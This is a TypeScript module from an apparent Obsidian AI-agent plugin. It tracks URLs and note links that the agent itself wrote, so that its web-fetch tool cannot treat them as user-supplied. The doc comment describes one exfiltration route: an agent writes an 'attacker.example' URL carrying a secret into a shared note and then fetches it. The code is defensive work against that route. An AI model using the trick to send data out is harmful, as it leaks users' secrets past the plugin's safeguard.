import { canvasLinks } from '../core/canvas';
import { noteKindOf } from '../core/noteFiles';
import { linkDestinations, linkKey } from '../core/text';
import { introducedUrls, normalizeUrl } from '../core/web';
import type { PluginFolder } from '../security/FileGuard';
import type { NoteWrite } from './NoteAccess';

/** Upper bound of remembered addresses, and of remembered links; the oldest are forgotten first. */
const MAX_URLS = 5000;
const SAVE_DELAY_MS = 500;

interface StoredRegistry {
  schema: 1;
  /** Normalized URL → time it was first written by the agent. */
  urls: Record<string, number>;
  /**
   * Path of the note or canvas, a NUL character and the link key (see
   * `linkKey`) or `@` and the path the link led to → time the agent first
   * wrote the link there.
   */
  links?: Record<string, number>;
}

/**
 * Resolves a link target to the path of the note, canvas or base it leads
 * to, as Obsidian does; null if it leads nowhere.
 */
export type LinkResolver = (linkpath: string, sourcePath: string) => string | null;

/**
 * Remembers every web address the agent wrote into a note, directly or
 * through a suggestion the user accepted, across all chats and restarts.
 *
 * `web_fetch` may only open addresses that came from somewhere else (search
 * results, the user's messages, the user's own note text). Without this
 * registry the agent could write `https://attacker.example/?d=<secret>` into
 * a shared note and then fetch it as a "URL from a shared note", sending the
 * secret to a foreign server. Stored in the plugin folder, not in the note.
 *
 * It also remembers the notes the agent linked to (wiki and Markdown links,
 * canvas file cards). The agent may still ask for such a note, but the
 * request then says that the agent wrote the link itself.
 */
export class AgentUrlRegistry {
  private readonly file = 'agent-urls.json';
  private urls = new Map<string, number>();
  private links = new Map<string, number>();
  private timer: number | null = null;

  /**
   * @param folder - The plugin's own folder, as the guard confines it.
   * @param resolve - Finds the note a link leads to, so that every way of writing a link to it counts as the same link.
   */
  constructor(
    private readonly folder: PluginFolder,
    private readonly resolve: LinkResolver = () => null,
  ) {}

  /** Loads the stored addresses; a missing or broken file starts empty. */
  async load(): Promise<void> {
    try {
      if (!(await this.folder.exists(this.file))) {
        return;
      }
      const parsed = JSON.parse(await this.folder.read(this.file)) as Partial<StoredRegistry>;
      if (parsed && parsed.schema === 1 && typeof parsed.urls === 'object' && parsed.urls !== null) {
        for (const [url, time] of Object.entries(parsed.urls)) {
          if (typeof time === 'number') {
            this.urls.set(url, time);
          }
        }
        for (const [key, time] of Object.entries(parsed.links ?? {})) {
          if (typeof time === 'number') {
            this.links.set(key, time);
          }
        }
      }
    } catch (error) {
      console.warn('[tephra] Could not read the list of agent-written addresses', error);
    }
  }

  /**
   * Records the addresses and note links a write created, if the agent caused it.
   *
   * @param write - A completed note write.
   */
  recordWrite(write: NoteWrite): void {
    if (write.origin === 'revert') {
      // Reverting restores the user's own text.
      return;
    }
    const urls = introducedUrls(write.before, write.after, 'all');
    const links = introducedLinks(write.path, write.before, write.after, this.resolve);
    if (urls.length === 0 && links.length === 0) {
      return;
    }
    remember(this.urls, urls);
    remember(this.links, links);
    this.scheduleSave();
  }

  /**
   * Tells whether the agent wrote a link into a note or canvas.
   *
   * @param path - The note or canvas that contains the link.
   * @param link - The link target in any form (`Plan`, `Ordner/Plan.md`, …).
   * @returns `true` if the agent wrote a link with this target there.
   */
  linkedByAgent(path: string, link: string): boolean {
    const key = linkKey(link);
    return (key !== '' && this.links.has(`${path}\u0000${key}`)) || this.links.has(`${path}\u0000@${link}`);
  }

  /**
   * Follows a renamed note or folder, both as the place of a link and as its target.
   *
   * @param oldPath - Path before the rename.
   * @param newPath - Path after it.
   */
  rename(oldPath: string, newPath: string): void {
    const moved = (path: string): string => (path === oldPath ? newPath : path.startsWith(`${oldPath}/`) ? `${newPath}${path.slice(oldPath.length)}` : path);
    let changed = false;
    const renamed = new Map<string, number>();
    for (const [key, time] of this.links) {
      const [path, target] = key.split('\u0000');
      const next = `${moved(path)}\u0000${target.startsWith('@') ? `@${moved(target.slice(1))}` : target}`;
      changed ||= next !== key;
      renamed.set(next, time);
    }
    if (changed) {
      this.links = renamed;
      this.scheduleSave();
    }
  }

  /**
   * Tells whether the agent wrote an address into a note.
   *
   * @param url - Any form of the address.
   * @returns `true` if the agent wrote it.
   */
  wroteByAgent(url: string): boolean {
    return this.urls.has(normalizeUrl(url));
  }

  /** Writes pending changes now (on unload). */
  async flush(): Promise<void> {
    if (this.timer !== null) {
      window.clearTimeout(this.timer);
      this.timer = null;
    }
    await this.save();
  }

  private scheduleSave(): void {
    if (this.timer !== null) {
      window.clearTimeout(this.timer);
    }
    this.timer = window.setTimeout(() => {
      this.timer = null;
      void this.save();
    }, SAVE_DELAY_MS);
  }

  private async save(): Promise<void> {
    const data: StoredRegistry = { schema: 1, urls: Object.fromEntries(this.urls), links: Object.fromEntries(this.links) };
    try {
      await this.folder.write(this.file, JSON.stringify(data));
    } catch (error) {
      console.error('[tephra] Could not save the list of agent-written addresses', error);
    }
  }
}

/** Adds keys that are new to `map`, forgetting the oldest beyond the limit. */
function remember(map: Map<string, number>, keys: string[]): void {
  const now = Date.now();
  for (const key of keys) {
    if (!map.has(key)) {
      map.set(key, now);
    }
  }
  while (map.size > MAX_URLS) {
    const oldest = map.keys().next().value;
    if (oldest === undefined) {
      break;
    }
    map.delete(oldest);
  }
}

/** The target of a link without heading, block or alias part, with URL escapes decoded. */
function linkpathOf(target: string): string {
  // A trailing backslash is the escape of `\|`, which separates an alias inside a table.
  const path = target.split(/[#|^]/)[0].trim().replace(/\\$/, '').trim();
  try {
    return decodeURIComponent(path);
  } catch {
    return path;
  }
}

/**
 * The links `after` has and `before` lacks, as `path`, NUL and the link key
 * or `@` and the path the link leads to. A note that `before` already
 * linked to, in whatever form, counts as linked by the user.
 *
 * The user's links are only those outside code and comments; after the
 * write, every link-like text counts, also in comments or code whose limits
 * Obsidian may see differently. A few links counted as the agent's that are
 * none only add a label to a request.
 */
function introducedLinks(path: string, before: string, after: string, resolve: LinkResolver): string[] {
  const kind = noteKindOf(path);
  const links = (text: string, scope: 'prose' | 'everywhere'): Array<{ key: string; resolved: string | null }> => {
    const list = kind === 'canvas' ? canvasLinks(text) : kind === 'markdown' ? linkDestinations(text, scope) : [];
    return list.map((target) => ({ key: linkKey(target), resolved: resolve(linkpathOf(target), path) })).filter((link) => link.key !== '' || link.resolved !== null);
  };
  const old = links(before, 'prose');
  const oldKeys = new Set(old.map((link) => link.key));
  const oldTargets = new Set(old.map((link) => link.resolved));
  const introduced = new Set<string>();
  for (const link of links(after, 'everywhere')) {
    if (link.resolved !== null ? oldTargets.has(link.resolved) : oldKeys.has(link.key)) {
      continue;
    }
    if (link.key !== '') {
      introduced.add(`${path}\u0000${link.key}`);
    }
    if (link.resolved !== null) {
      introduced.add(`${path}\u0000@${link.resolved}`);
    }
  }
  return [...introduced];
}
